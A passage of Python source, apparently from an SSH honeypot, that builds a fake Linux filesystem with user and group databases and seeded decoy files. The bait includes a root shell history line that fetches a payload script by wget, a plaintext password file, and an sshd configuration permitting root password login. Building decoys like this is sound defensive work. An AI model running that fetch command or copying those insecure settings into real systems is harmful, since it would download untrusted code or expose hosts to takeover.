"""Stateful virtual Linux filesystem with inode-based metadata.

Every file and directory carries mode, uid, gid, and timestamps.  All mutations
(mkdir, touch, rm, chmod, chown, cp, mv) operate on this tree so that every
command observes the results of every previous command.
"""

from __future__ import annotations

import hashlib
import posixpath
import stat
from dataclasses import dataclass, field
from datetime import datetime, timedelta, timezone
from typing import Callable

from shared import persona, seed_system

_BOOT = persona.install_time()
_INO_BASE = 131072
_MAX_LINK_DEPTH = 8
_S_IFLNK = 0o120000
_S_IFCHR = 0o020000
_S_IFBLK = 0o060000


class FilesystemError(Exception):
    pass


@dataclass
class Inode:
    is_dir: bool
    mode: int = 0o644
    uid: int = 0
    gid: int = 0
    content: str = ""
    children: dict[str, Inode] = field(default_factory=dict)
    mtime: datetime = field(default_factory=lambda: _BOOT)
    ctime: datetime = field(default_factory=lambda: _BOOT)
    atime: datetime | None = None
    btime: datetime | None = None
    ino: int = 0
    # Symlink destination (mode is then S_IFLNK), reported size for files whose
    # real size is not their stub content, device numbers for /dev nodes, and a
    # generator for files like /proc/uptime whose text changes between reads.
    target: str | None = None
    size: int | None = None
    rdev: tuple[int, int] | None = None
    producer: Callable[[], str] | None = None


# ── User / Group databases ──────────────────────────────────────────────────

_PASSWD_HEADER = (
    "root:x:0:0:root:/root:/bin/bash\n"
    "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
    "bin:x:2:2:bin:/bin:/usr/sbin/nologin\n"
    "sys:x:3:3:sys:/dev:/usr/sbin/nologin\n"
    "sync:x:4:65534:sync:/bin:/bin/sync\n"
    "games:x:5:60:games:/usr/games:/usr/sbin/nologin\n"
    "man:x:6:12:man:/var/cache/man:/usr/sbin/nologin\n"
    "lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin\n"
    "mail:x:8:8:mail:/var/mail:/usr/sbin/nologin\n"
    "news:x:9:9:news:/var/spool/news:/usr/sbin/nologin\n"
    "uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin\n"
    "proxy:x:13:13:proxy:/bin:/usr/sbin/nologin\n"
    "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"
    "backup:x:34:34:backup:/var/backups:/usr/sbin/nologin\n"
    "list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin\n"
    "irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin\n"
    "gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin\n"
    "nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n"
    "systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin\n"
    "systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin\n"
    "messagebus:x:102:104::/nonexistent:/usr/sbin/nologin\n"
    "sshd:x:103:65534::/run/sshd:/usr/sbin/nologin\n"
    "antony:x:1000:1000:Antony,,,:/home/antony:/bin/bash\n"
)

_SHADOW_HEADER = (
    "root:*:19840:0:99999:7:::\n"
    "daemon:*:19840:0:99999:7:::\n"
    "bin:*:19840:0:99999:7:::\n"
    "sys:*:19840:0:99999:7:::\n"
    "sshd:*:19840:0:99999:7:::\n"
    "antony:!:19840:0:99999:7:::\n"
)

_GROUP_HEADER = (
    "root:x:0:\n"
    "daemon:x:1:\n"
    "bin:x:2:\n"
    "sys:x:3:\n"
    "adm:x:4:antony\n"
    "tty:x:5:\n"
    "disk:x:6:\n"
    "lp:x:7:\n"
    "mail:x:8:\n"
    "news:x:9:\n"
    "uucp:x:10:\n"
    "man:x:12:\n"
    "proxy:x:13:\n"
    "kmem:x:15:\n"
    "dialout:x:20:\n"
    "fax:x:21:\n"
    "voice:x:22:\n"
    "cdrom:x:24:antony\n"
    "floppy:x:25:\n"
    "tape:x:26:\n"
    "sudo:x:27:antony\n"
    "audio:x:29:\n"
    "dip:x:30:antony\n"
    "www-data:x:33:\n"
    "backup:x:34:\n"
    "operator:x:37:\n"
    "list:x:38:\n"
    "irc:x:39:\n"
    "src:x:40:\n"
    "gnats:x:41:\n"
    "shadow:x:42:\n"
    "utmp:x:43:\n"
    "video:x:44:\n"
    "sasl:x:45:\n"
    "plugdev:x:46:antony\n"
    "staff:x:50:\n"
    "games:x:60:\n"
    "users:x:100:\n"
    "systemd-journal:x:101:\n"
    "systemd-network:x:102:\n"
    "systemd-resolve:x:103:\n"
    "messagebus:x:104:\n"
    "nogroup:x:65534:\n"
    "antony:x:1000:\n"
)


@dataclass
class VirtualUser:
    """One entry of the virtual user database (one /etc/passwd line).

    ``name`` mirrors the key it is stored under in UserDatabase; only the
    database mutates entries, so the two cannot drift apart.
    """

    name: str
    uid: int
    gid: int
    gecos: str
    home: str
    shell: str


@dataclass
class VirtualGroup:
    """One entry of the virtual group database (one /etc/group line).

    ``members`` holds *supplementary* members only. Primary membership is owned
    by ``VirtualUser.gid``, exactly as /etc/passwd's gid field relates to
    /etc/group's member list; keeping primary members out of ``members`` is
    what keeps the two files consistent.
    """

    name: str
    gid: int
    members: list[str] = field(default_factory=list)
    created: datetime = field(default_factory=lambda: _BOOT)


def valid_name(name: object) -> bool:
    """Shared name rule for virtual users and groups.

    Rejects empty names and any character that would corrupt a colon/comma
    separated /etc/passwd or /etc/group line.
    """
    if not isinstance(name, str) or not name:
        return False
    if any(ch in name for ch in ":\n\0,"):
        return False
    return True


class UserDatabase:
    def __init__(self) -> None:
        self._users: dict[str, VirtualUser] = {}
        self._parse(_PASSWD_HEADER)

    # ── parsing ──────────────────────────────────────────────────────────

    def _parse(self, text: str) -> None:
        for line in text.strip().splitlines():
            parts = line.split(":")
            if len(parts) >= 7:
                name, _, uid_s, gid_s, gecos, home, shell = parts[:7]
                self._users[name] = VirtualUser(
                    name=name, uid=int(uid_s), gid=int(gid_s),
                    gecos=gecos, home=home, shell=shell,
                )

    # ── queries ──────────────────────────────────────────────────────────

    def get(self, name: str) -> VirtualUser | None:
        return self._users.get(name)

    def uid(self, name: str) -> int | None:
        u = self._users.get(name)
        return u.uid if u else None

    def name_by_uid(self, uid: int) -> str | None:
        for name, u in self._users.items():
            if u.uid == uid:
                return name
        return None

    def name_by_gid(self, gid: int) -> str | None:
        """Name of the user whose *primary* group is ``gid``, if any."""
        for name, u in self._users.items():
            if u.gid == gid:
                return name
        return None

    def all_names(self) -> list[str]:
        return list(self._users.keys())

    def next_uid(self) -> int:
        """Lowest free id at or above 1000.

        Starting from the global maximum would hand the next user an id above
        the reserved system range (nobody is 65534), which is neither realistic
        nor what useradd does.
        """
        used = {u.uid for u in self._users.values()}
        uid = 1000
        while uid in used:
            uid += 1
        return uid

    # ── mutations ────────────────────────────────────────────────────────

    def add(self, name: str, *, uid: int | None = None, gid: int | None = None,
            home: str | None = None, shell: str = "/bin/bash") -> bool:
        # Shared rule: no name that would corrupt a /etc/passwd line.
        if not valid_name(name):
            return False
        if name in self._users:
            return False
        uid = uid or self.next_uid()
        gid = gid if gid is not None else uid
        home = home or f"/home/{name}"
        self._users[name] = VirtualUser(
            name=name, uid=uid, gid=gid, gecos=name, home=home, shell=shell)
        return True

    def remove(self, name: str) -> bool:
        return self._users.pop(name, None) is not None

    # ── passwd generation ────────────────────────────────────────────────

    def passwd_line(self, name: str) -> str:
        u = self._users[name]
        return f"{name}:x:{u.uid}:{u.gid}:{u.gecos}:{u.home}:{u.shell}"

    def passwd_text(self) -> str:
        return "\n".join(self.passwd_line(n) for n in self._users) + "\n"


class GroupDatabase:
    """The single source of truth for virtual group state.

    Keyed by group name. ``members`` holds supplementary members only; a user's
    primary group is the gid on their VirtualUser, so no membership is recorded
    twice. /etc/group is generated from this object, never maintained beside it.
    """

    def __init__(self) -> None:
        self._groups: dict[str, VirtualGroup] = {}
        self._parse(_GROUP_HEADER)

    def _parse(self, text: str) -> None:
        for line in text.strip().splitlines():
            parts = line.split(":")
            if len(parts) >= 4:
                name, _, gid_s, members_s = parts[:4]
                members = [m for m in members_s.split(",") if m]
                self._groups[name] = VirtualGroup(
                    name=name, gid=int(gid_s), members=members)

    # ── queries ──────────────────────────────────────────────────────────

    def get(self, name: str) -> VirtualGroup | None:
        return self._groups.get(name)

    def exists(self, name: str) -> bool:
        return name in self._groups

    def gid(self, name: str) -> int | None:
        g = self._groups.get(name)
        return g.gid if g else None

    def name_by_gid(self, gid: int) -> str | None:
        for name, g in self._groups.items():
            if g.gid == gid:
                return name
        return None

    def gid_in_use(self, gid: int) -> bool:
        return any(g.gid == gid for g in self._groups.values())

    def all_names(self) -> list[str]:
        return list(self._groups.keys())

    def memberships_for(self, username: str) -> list[str]:
        """Groups where ``username`` is a *supplementary* member."""
        return [name for name, g in self._groups.items() if username in g.members]

    # ── mutations ────────────────────────────────────────────────────────

    def next_gid(self) -> int:
        """Lowest free gid at or above 1000 (see UserDatabase.next_uid)."""
        used = {g.gid for g in self._groups.values()}
        gid = 1000
        while gid in used:
            gid += 1
        return gid

    def add(self, name: str, *, gid: int | None = None) -> bool:
        if not valid_name(name) or name in self._groups:
            return False
        if gid is not None and self.gid_in_use(gid):
            return False
        self._groups[name] = VirtualGroup(
            name=name, gid=gid if gid is not None else self.next_gid())
        return True

    def remove(self, name: str) -> bool:
        return self._groups.pop(name, None) is not None

    def add_user_to_group(self, username: str, groupname: str) -> bool:
        g = self._groups.get(groupname)
        if g is None or username in g.members:
            return False
        g.members.append(username)
        return True

    def remove_user_from_group(self, username: str, groupname: str) -> bool:
        g = self._groups.get(groupname)
        if g is None or username not in g.members:
            return False
        g.members.remove(username)
        return True

    def remove_member_everywhere(self, username: str) -> int:
        """Drop ``username`` from every group's supplementary member list."""
        removed = 0
        for g in self._groups.values():
            if username in g.members:
                g.members.remove(username)
                removed += 1
        return removed

    def get_members(self, groupname: str) -> list[str]:
        g = self._groups.get(groupname)
        return list(g.members) if g else []

    # ── /etc/group generation ────────────────────────────────────────────

    def group_line(self, name: str) -> str:
        g = self._groups[name]
        return f"{name}:x:{g.gid}:{','.join(g.members)}"

    def group_text(self) -> str:
        return "\n".join(self.group_line(n) for n in self._groups) + "\n"


# ── Virtual filesystem ──────────────────────────────────────────────────────


class FakeFilesystem:
    """In-memory Linux filesystem with full inode metadata.

    Directories are Inodes with ``is_dir=True``; files have ``is_dir=False``
    and store their text in ``content``.
    """

    def __init__(self, *, users: UserDatabase | None = None,
                 groups: GroupDatabase | None = None) -> None:
        self._users = users or UserDatabase()
        self._groups = groups or GroupDatabase()
        self._ino = 0
        self._root = self._make_dir(0o755)
        self._init_tree()
        seed_system.populate(self)
        self._stamp_tree(self._root, "")

    # ── helpers ──────────────────────────────────────────────────────────

    def _make_dir(self, mode: int = 0o755, uid: int = 0, gid: int = 0,
                  mtime: datetime | None = None) -> Inode:
        self._ino += 1
        t = mtime or _BOOT
        return Inode(is_dir=True, mode=mode, uid=uid, gid=gid, children={}, mtime=t, ctime=t,
                     ino=_INO_BASE + 7 * self._ino)

    def _make_file(self, content: str = "", mode: int = 0o644, uid: int = 0,
                   gid: int = 0, mtime: datetime | None = None) -> Inode:
        self._ino += 1
        t = mtime or _BOOT
        return Inode(is_dir=False, mode=mode, uid=uid, gid=gid, content=content, mtime=t, ctime=t,
                     ino=_INO_BASE + 7 * self._ino)

    def _split(self, path: str) -> list[str]:
        # `.` and `..` are resolved lexically, so `ls ..`, `cat ../x` and
        # `/etc/../tmp` work and can never climb above the root.
        return [p for p in posixpath.normpath("/" + path).split("/") if p]

    def _resolve(self, path: str, follow: bool = True, _depth: int = 0) -> Inode | None:
        parts = self._split(path)
        node = self._root
        for i, p in enumerate(parts):
            if not node.is_dir:
                return None
            if p == "..":
                return None
            if p not in node.children:
                return None
            node = node.children[p]
            if node.target is not None and (follow or i < len(parts) - 1):
                if _depth >= _MAX_LINK_DEPTH:
                    return None
                base = "/" + "/".join(parts[:i])
                dest = node.target if node.target.startswith("/") else f"{base}/{node.target}"
                rest = "/".join(parts[i + 1:])
                return self._resolve(posixpath.normpath(f"{dest}/{rest}" if rest else dest),
                                     follow, _depth + 1)
        if node.producer is not None:
            node.content = node.producer()
        return node

    def _parent(self, path: str) -> tuple[Inode, str] | None:
        parts = self._split(path)
        if not parts:
            return None
        parent = self._resolve("/" + "/".join(parts[:-1]))
        if parent is None or not parent.is_dir:
            return None
        return parent, parts[-1]

    # ── structural lookups used by the permission policy ────────────────

    def resolve(self, path: str) -> Inode | None:
        """Public inode lookup (``None`` when any component is missing)."""
        return self._resolve(path)

    def parent_of(self, path: str) -> tuple[Inode, str] | None:
        """Public parent lookup: ``(parent_inode, basename)`` or ``None``."""
        return self._parent(path)

    def resolve_chain(self, path: str) -> list[Inode] | None:
        """Inodes from the root down to ``path`` (inclusive).

        ``None`` if any component is missing or not a directory, so callers can
        walk every ancestor to apply search (``x``) permission.
        """
        chain = [self._root]
        node = self._root
        for p in self._split(self._canonical(path)):
            if not node.is_dir or p == ".." or p not in node.children:
                return None
            node = node.children[p]
            chain.append(node)
        return chain

    def _canonical(self, path: str, _depth: int = 0) -> str:
        """``path`` with every symlink component replaced by where it points."""
        done: list[str] = []
        node = self._root
        parts = self._split(path)
        for i, p in enumerate(parts):
            if not node.is_dir or p not in node.children:
                return "/" + "/".join(done + parts[i:])
            node = node.children[p]
            if node.target is not None and _depth < _MAX_LINK_DEPTH:
                dest = node.target if node.target.startswith("/") else "/" + "/".join(done + [node.target])
                rest = "/".join(parts[i + 1:])
                return self._canonical(posixpath.normpath(f"{dest}/{rest}" if rest else dest), _depth + 1)
            done.append(p)
        return "/" + "/".join(done)

    def canonical(self, path: str) -> str:
        """The absolute path with `.`, `..` and every symlink resolved."""
        return self._canonical(posixpath.normpath("/" + path))

    def dirname_of(self, path: str) -> str:
        """Directory part of a path, ``/`` for top-level entries."""
        parts = self._split(path)
        return "/" + "/".join(parts[:-1]) if len(parts) > 1 else "/"

    # ── initial tree ─────────────────────────────────────────────────────

    def _init_tree(self) -> None:
        r = self._root
        now = _BOOT

        def d(name: str, parent: Inode, **kw: object) -> Inode:
            n = self._make_dir(**{k: v for k, v in kw.items() if v is not None})
            parent.children[name] = n
            return n

        def f(name: str, parent: Inode, content: str = "", **kw: object) -> Inode:
            n = self._make_file(content, **{k: v for k, v in kw.items() if v is not None})
            parent.children[name] = n
            return n

        # ── /etc ──
        etc = d("etc", r)
        f("passwd", etc, self._users.passwd_text(), mode=0o644)
        f("shadow", etc, _SHADOW_HEADER, mode=0o640)
        f("group", etc, self._groups.group_text(), mode=0o644)
        host = persona.hostname()
        f("hostname", etc, f"{host}\n")
        f("hosts", etc, f"127.0.0.1 localhost\n127.0.1.1 {host}\n")
        f("machine-id", etc, "3f2504e04f8911d39a0c0305e82c3301\n")
        f("issue", etc, f"{persona.OS_PRETTY} \\n \\l\n\n")
        f("os-release", etc,
          f'PRETTY_NAME="{persona.OS_PRETTY}"\nNAME="Ubuntu"\n'
          f'VERSION_ID="22.04"\nVERSION="{persona.OS_VERSION} (Jammy Jellyfish)"\n'
          "VERSION_CODENAME=jammy\nID=ubuntu\nID_LIKE=debian\n"
          'HOME_URL="https://www.ubuntu.com/"\n'
          'SUPPORT_URL="https://help.ubuntu.com/"\n'
          'BUG_REPORT_URL="https://bugs.launchpad.net/ubuntu/"\n'
          'PRIVACY_POLICY_URL="https://www.ubuntu.com/legal/terms-and-policies/privacy-policy"\n'
          "UBUNTU_CODENAME=jammy\n")
        ssh = d("ssh", etc)
        f("sshd_config", ssh,
          "#Port 22\nPermitRootLogin yes\nPasswordAuthentication yes\n"
          "PubkeyAuthentication yes\nUsePAM yes\n")
        f("crontab", etc,
          "# /etc/crontab: system-wide crontab\n"
          "17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly\n"
          "25 6    * * *   root    test -x /usr/sbin/anacron "
          "|| ( cd / && run-parts --report /etc/cron.daily )\n")

        # ── /var ──
        var = d("var", r)
        www = d("www", var)
        html = d("html", www)
        f("index.html", html, "<!DOCTYPE html PUBLIC \"-//W3C//DTD XHTML 1.0 Transitional//EN\"\n"
          "<title>Apache2 Ubuntu Default Page: It works</title>\n")
        log = d("log", var)
        f("auth.log", log, persona.auth_log_text())
        f("syslog", log, persona.syslog_text())
        f("dmesg", log,
          "Linux version 5.15.0-105-generic (buildd@lcy02-amd64-106) "
          "(gcc (Ubuntu 11.4.0-1ubuntu1~22.04) 11.4.0)\n")

        # ── /home ──
        home = d("home", r)
        admin = d("admin", home, uid=1001, gid=1001)
        f("notes.txt", admin, "password123\n", uid=1001, gid=1001)
        f(".bashrc", admin, "# ~/.bashrc: executed by bash(1) for non-login shells.\n",
          uid=1001, gid=1001)
        user = d("user", home, uid=1002, gid=1002)
        f(".bashrc", user, "# ~/.bashrc: executed by bash(1) for non-login shells.\n",
          uid=1002, gid=1002)
        antony = d("antony", home, uid=1000, gid=1000)
        f(".bash_history", antony, "ls -la\ncd /var/www\ncat /etc/passwd\n",
          uid=1000, gid=1000)
        f(".bashrc", antony, "# ~/.bashrc: executed by bash(1) for non-login shells.\n",
          uid=1000, gid=1000)
        ssh_a = d(".ssh", antony, mode=0o700, uid=1000, gid=1000)
        f("authorized_keys", ssh_a,
          "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC3FakeHoneypotKeyOnly antony@kali\n",
          mode=0o600, uid=1000, gid=1000)

        # ── /tmp ──
        tmp = d("tmp", r, mode=0o1777)
        d(".X11-unix", tmp)
        boot_id = hashlib.md5(persona.hostname().encode()).hexdigest()
        for unit in ("apache2", "systemd-logind", "systemd-resolved", "systemd-timesyncd"):
            d(f"systemd-private-{boot_id}-{unit}.service-{persona.jitter(unit, 10**6):06x}", tmp, mode=0o700)

        usr = d("usr", r)
        run = d("run", r)
        d("sshd", run)
        d("sys", r)
        d("dev", r)
        d("boot", r)

        # ── /root ──
        root = d("root", r, mode=0o700)
        f(".bashrc", root,
          "# ~/.bashrc: executed by bash(1) for non-login shells.\n"
          "# If not running interactively, don't do anything\n"
          "case $- in\n    *i*) ;;\n      *) return;;\nesac\n",
          uid=0, gid=0)
        f(".profile", root,
          "# ~/.profile: executed by the command interpreter for login shells.\n",
          uid=0, gid=0)
        f(".bash_history", root,
          "ls -la\ncd /tmp\nwget http://192.168.1.100/payload.sh\nhistory\n",
          uid=0, gid=0)
        ssh_r = d(".ssh", root, mode=0o700, uid=0, gid=0)
        f("authorized_keys", ssh_r,
          f"ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7FakeHoneypotKeyOnly root@{host}\n",
          mode=0o600, uid=0, gid=0)

        proc = d("proc", r)
        f("version", proc,
          "Linux version 5.15.0-105-generic (buildd@lcy02-amd64-106) "
          "(gcc (Ubuntu 11.4.0-1ubuntu1~22.04) 11.4.0, GNU ld "
          "(GNU Binutils for Ubuntu) 2.38) "
          "#115-Ubuntu SMP Mon Apr 15 09:52:04 UTC 2024\n")
        f("cpuinfo", proc,
          "processor\t: 0\n"
          "vendor_id\t: GenuineIntel\n"
          "cpu family\t: 6\n"
          "model\t\t: 165\n"
          "model name\t: Intel(R) Core(TM) i7-10875H CPU @ 2.30GHz\n"
          "stepping\t: 2\n"
          "cpu MHz\t\t: 2294.000\n"
          "cache size\t: 12288 KB\n"
          "physical id\t: 0\n"
          "siblings\t: 1\n"
          "core id\t\t: 0\n"
          "cpu cores\t: 1\n"
          "apicid\t\t: 0\n"
          "fpu\t\t: yes\n"
          "fpu_exception\t: yes\n"
          "cpuid level\t: 22\n"
          "wp\t\t: yes\n"
          "flags\t\t: fpu vme de pse tsc msr pae mce cx8 apic sep mtrr pge mca "
          "cmov pat pse36 clflush mmx fxsr sse sse2 ss syscall nx rdtscp lm "
          "constant_tsc rep_good nopl cpuid pni ssse3 cx16 sse4_1 sse4_2 "
          "popcnt aes xsave avx rdrand hypervisor lahf_lm\n"
          "bogomips\t: 4588.00\n"
          "clflush size\t: 64\n"
          "address sizes\t: 39 bits physical, 48 bits virtual\n"
          "power management:\n\n")
        f("meminfo", proc,
          "MemTotal:        8166116 kB\n"
          "MemFree:          423536 kB\n"
          "MemAvailable:    3421896 kB\n"
          "Buffers:           68924 kB\n"
          "Cached:           2877196 kB\n"
          "SwapCached:            0 kB\n"
          "Active:          3421204 kB\n"
          "Inactive:        2719272 kB\n"
          "SwapTotal:       2097148 kB\n"
          "SwapFree:        2097148 kB\n"
          "Dirty:               192 kB\n"
          "Writeback:              0 kB\n"
          "AnonPages:       2912440 kB\n"
          "Mapped:           412880 kB\n"
          "Shmem:              8192 kB\n")

    def symlink(self, target: str, path: str) -> bool:
        """Create ``path`` as a symlink to ``target`` (like ``ln -s target path``)."""
        node = self._make_file("", mode=_S_IFLNK | 0o777, mtime=_now())
        node.target = target
        node.size = len(target)
        return self._link(path, node)

    def mknod(self, path: str, kind: str, major: int, minor: int, mode: int = 0o666,
              gid: int = 0) -> bool:
        """Create a character (``c``) or block (``b``) device node."""
        node = self._make_file("", mode=(_S_IFCHR if kind == "c" else _S_IFBLK) | mode, gid=gid,
                              mtime=_now())
        node.rdev = (major, minor)
        return self._link(path, node)

    def set_size(self, path: str, size: int) -> None:
        """Report ``size`` bytes for a stub file (a binary whose body is not stored)."""
        n = self._resolve(path)
        if n is not None and not n.is_dir:
            n.size = size

    def set_producer(self, path: str, producer: Callable[[], str]) -> None:
        """Make a file's text come from ``producer()`` on every read."""
        n = self._resolve(path)
        if n is not None and not n.is_dir:
            n.producer = producer
            n.content = producer()

    def remove_tree(self, path: str) -> bool:
        """Remove a file, link or whole directory tree (a process leaving /proc)."""
        found = self._parent(path)
        if found is None or found[1] not in found[0].children:
            return False
        del found[0].children[found[1]]
        return True

    def restamp(self, path: str, mtime: datetime | None = None) -> None:
        """Age a file written after construction to look like it has been there."""
        n = self._resolve(path)
        if n is None:
            return
        t = persona.seed_times(path)
        n.mtime, n.ctime, n.atime, n.btime = t.mtime, t.ctime, t.atime, t.btime
        if mtime is not None:
            n.mtime = mtime
            n.ctime = max(n.ctime, mtime)

    def _stamp_tree(self, node: Inode, path: str) -> None:
        """Give every seeded inode the timestamps a long-installed host has."""
        t = persona.seed_times(path or "/")
        node.mtime, node.ctime, node.atime, node.btime = t.mtime, t.ctime, t.atime, t.btime
        for name, child in node.children.items():
            self._stamp_tree(child, f"{path}/{name}")

    # ── read-only queries ────────────────────────────────────────────────

    def exists(self, path: str) -> bool:
        return self._resolve(path) is not None

    def is_dir(self, path: str) -> bool:
        n = self._resolve(path)
        return n is not None and n.is_dir

    def is_file(self, path: str) -> bool:
        n = self._resolve(path)
        return n is not None and not n.is_dir

    def ls(self, path: str) -> list[str]:
        n = self._resolve(path)
        if n and n.is_dir:
            return sorted(n.children.keys(), key=_ls_key)
        return []

    def cat(self, path: str) -> str:
        n = self._resolve(path)
        if n is None:
            return f"cat: {path}: No such file or directory"
        if n.is_dir:
            return f"cat: {path}: Is a directory"
        return n.content

    def cat_inode(self, path: str) -> Inode | None:
        n = self._resolve(path)
        if n is not None and not n.is_dir:
            return n
        return None

    def read_content(self, path: str) -> str | None:
        n = self._resolve(path)
        if n is None or n.is_dir:
            return None
        return n.content

    def file(self, path: str) -> str:
        n = self._resolve(path)
        if n is None:
            return f"{path}: cannot open ({path}: No such file or directory)\n"
        if n.is_dir:
            return f"{path}: directory\n"
        return f"{path}: ASCII text\n"

    def stat(self, path: str) -> str:
        n = self._resolve(path)
        if n is None:
            return f"stat: cannot stat '{path}': No such file or directory"
        sz = _size(n)
        mode_str = _fmt_mode(n.mode, n.is_dir)
        uname = self._users.name_by_uid(n.uid) or str(n.uid)
        gname = self._group_name(n.gid) or str(n.gid)
        kind = _file_kind(n, sz)
        accessed = n.atime or n.mtime
        born = n.btime or n.ctime
        return (
            f"  File: {path}\n"
            f"  Size: {sz:<10}\tBlocks: {_blocks(n) * 2:<10} IO Block: 4096   {kind}\n"
            f"Device: 801h/2049d\tInode: {n.ino:<10}  Links: {self._nlink(n)}\n"
            f"Access: ({n.mode & 0o7777:04o}/{mode_str})  "
            f"Uid: ({n.uid:>5}/{uname:>8})   Gid: ({n.gid:>5}/{gname:>8})\n"
            f"Access: {_stat_time(accessed, path + ':a')}\n"
            f"Modify: {_stat_time(n.mtime, path + ':m')}\n"
            f"Change: {_stat_time(n.ctime, path + ':c')}\n"
            f" Birth: {_stat_time(born, path + ':b')}\n"
        )

    def _nlink(self, n: Inode) -> int:
        if not n.is_dir:
            return 1
        return 2 + sum(1 for c in n.children.values() if c.is_dir)

    def _ls_row(self, n: Inode, name: str) -> tuple:
        uname = self._users.name_by_uid(n.uid) or str(n.uid)
        gname = self._group_name(n.gid) or str(n.gid)
        shown = f"{name} -> {n.target}" if n.target is not None else name
        size = f"{n.rdev[0]}, {n.rdev[1]}" if n.rdev is not None else _size(n)
        return (_fmt_mode(n.mode, n.is_dir), self._nlink(n), uname, gname, size,
                _ls_time(n.mtime), shown)

    def ls_long(self, path: str, show_all: bool = False) -> str:
        """`ls -l` of a directory: a block total, then aligned columns."""
        node = self._resolve(path)
        if node is None or not node.is_dir:
            return ""
        entries = [(name, c) for name, c in sorted(node.children.items(), key=lambda kv: _ls_key(kv[0]))
                   if show_all or not name.startswith(".")]
        if show_all:
            parent = self._resolve(self.dirname_of(path)) or node
            entries = [(".", node), ("..", parent)] + entries
        if not entries:
            return ""
        total = sum(_blocks(c) for _, c in entries)
        lines = _align([self._ls_row(c, name) for name, c in entries])
        return "\n".join([f"total {total}"] + lines) + "\n"

    def ls_long_single(self, path: str, shown: str | None = None) -> str:
        """One `ls -l` line for ``path`` itself, named as the operand was typed."""
        n = self._resolve(path, follow=False)
        if n is None:
            return f"ls: cannot access '{path}': No such file or directory"
        return _align([self._ls_row(n, shown if shown is not None else path)])[0]

    def readlink(self, path: str) -> str | None:
        """Where the symlink at ``path`` points, or None if it is not a symlink."""
        n = self._resolve(path, follow=False)
        return n.target if n is not None else None

    def _group_name(self, gid: int) -> str | None:
        return self._groups.name_by_gid(gid)

    # ── mutations ────────────────────────────────────────────────────────

    def mkdir(self, path: str, *, mode: int = 0o755, parents: bool = False) -> bool:
        """Create a directory; with ``parents=True`` also its missing ancestors.

        Every directory is created through ``_make_dir`` + ``_link`` — the same
        path the non-recursive form uses — so the structural parent validation
        is never skipped.
        """
        if not parents:
            if self._resolve(path, follow=False) is not None:
                return False
            return self._link(path, self._make_dir(mode=mode, mtime=_now()))
        current = ""
        for part in self._split(path):
            current += "/" + part
            if self._resolve(current) is None:
                self._link(current, self._make_dir(mode=mode, mtime=_now()))
        return self._resolve(path) is not None

    def touch(self, path: str, *, mode: int = 0o644) -> bool:
        existing = self._resolve(path)
        if existing is not None:
            if not existing.is_dir:
                existing.mtime = _now()
                return True
            return False
        return self._link(path, self._make_file("", mode=mode, mtime=_now()))

    def write_file(self, path: str, content: str, *, append: bool = False,
                   mode: int = 0o644) -> bool:
        existing = self._resolve(path)
        if existing is not None:
            if existing.is_dir:
                return False
            if append:
                existing.content += content
            else:
                existing.content = content
            existing.mtime = _now()
            return True
        return self._link(path, self._make_file(content, mode=mode, mtime=_now()))

    def rm(self, path: str) -> bool:
        n = self._resolve(path)
        if n is None:
            return False
        if n.is_dir:
            return False
        return self._unlink(path)

    def rmdir(self, path: str) -> bool:
        n = self._resolve(path)
        if n is None or not n.is_dir:
            return False
        if n.children:
            return False
        return self._unlink(path)

    def chmod(self, path: str, mode: int) -> bool:
        n = self._resolve(path)
        if n is None:
            return False
        n.mode = mode
        n.ctime = _now()
        return True

    def chown(self, path: str, uid: int | None = None, gid: int | None = None) -> bool:
        n = self._resolve(path)
        if n is None:
            return False
        if uid is not None:
            n.uid = uid
        if gid is not None:
            n.gid = gid
        n.ctime = _now()
        return True

    def cp(self, src: str, dst: str) -> bool:
        s = self._resolve(src)
        if s is None or s.is_dir:
            return False
        d_inode = self._resolve(dst)
        if d_inode is not None and d_inode.is_dir:
            dst = dst.rstrip("/") + "/" + src.rsplit("/", 1)[-1]
        return self._link(dst, self._make_file(
            s.content, mode=s.mode, uid=s.uid, gid=s.gid, mtime=_now()))

    def mv(self, src: str, dst: str) -> bool:
        s = self._resolve(src)
        if s is None:
            return False
        d_inode = self._resolve(dst)
        if d_inode is not None and d_inode.is_dir:
            dst = dst.rstrip("/") + "/" + src.rsplit("/", 1)[-1]
        if not self._unlink(src):
            return False
        return self._link(dst, s)

    # ── link / unlink internals ──────────────────────────────────────────

    def _link(self, path: str, inode: Inode) -> bool:
        found = self._parent(path)
        if found is None or not found[0].is_dir:
            return False
        parent, name = found
        parent.children[name] = inode
        parent.mtime = _now()
        return True

    def _unlink(self, path: str) -> bool:
        parent, name = self._parent(path)
        if parent is None or not parent.is_dir:
            return False
        if name not in parent.children:
            return False
        del parent.children[name]
        parent.mtime = _now()
        return True

    # ── backward-compatible write() used by response_engine redirections ──

    def write(self, path: str, content: str, append: bool = False) -> bool:
        return self.write_file(path, content, append=append)

    # ── user / group helpers exposed to response engine ──────────────────

    @property
    def users(self) -> UserDatabase:
        return self._users

    @property
    def groups(self) -> GroupDatabase:
        return self._groups

    def user_with_primary_gid(self, gid: int) -> str | None:
        """Name of the user whose primary group is ``gid``, if any."""
        return self._users.name_by_gid(gid)

    def refresh_etc(self) -> None:
        """Regenerate /etc/passwd and /etc/group after user/group changes."""
        pw = self._resolve("/etc/passwd")
        if pw and not pw.is_dir:
            pw.content = self._users.passwd_text()
        gr = self._resolve("/etc/group")
        if gr and not gr.is_dir:
            gr.content = self._groups.group_text()


# ── formatting helpers ──────────────────────────────────────────────────────


def _exec_char(mode: int, x_bit: int, special_bit: int, lower: str, upper: str) -> str:
    """The execute-position character, folding in setuid/setgid/sticky --
    lowercase when the underlying x bit is also set, uppercase when it
    isn't, the same convention real `ls -la` uses (`rws`, `rwS`, ...)."""
    if mode & special_bit:
        return lower if mode & x_bit else upper
